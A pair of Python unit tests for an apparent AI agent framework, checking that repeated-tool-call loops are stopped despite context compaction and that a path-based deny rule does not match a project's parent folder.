def test_a_loop_is_still_stopped_when_the_context_is_compacted_at_each_turn(tmp_path):
    async def stuck(payload):
        return reply(name="glob", args={"pattern": "*"}) if payload.get("tool_choice") != "none" and "tools" in payload else reply("summary")

    result = asyncio.run(Agent(stuck, tmp_path, config=AgentConfig(compact_tokens=50, keep_tail=2)).run("go " + "x" * 2000))
    assert result["subtype"] == "repeated_call" and result["num_turns"] == 4


def test_a_rule_for_a_folder_in_the_project_does_not_fit_a_parent_of_the_project(tmp_path):
    work = tmp_path / "build" / "app"
    work.mkdir(parents=True)
    ToolRegistry(work, PermissionEngine("yolo", deny=("write_file(build/*)",))).call("write_file", {"path": "a.txt", "content": "1"})
    assert (work / "a.txt").exists()
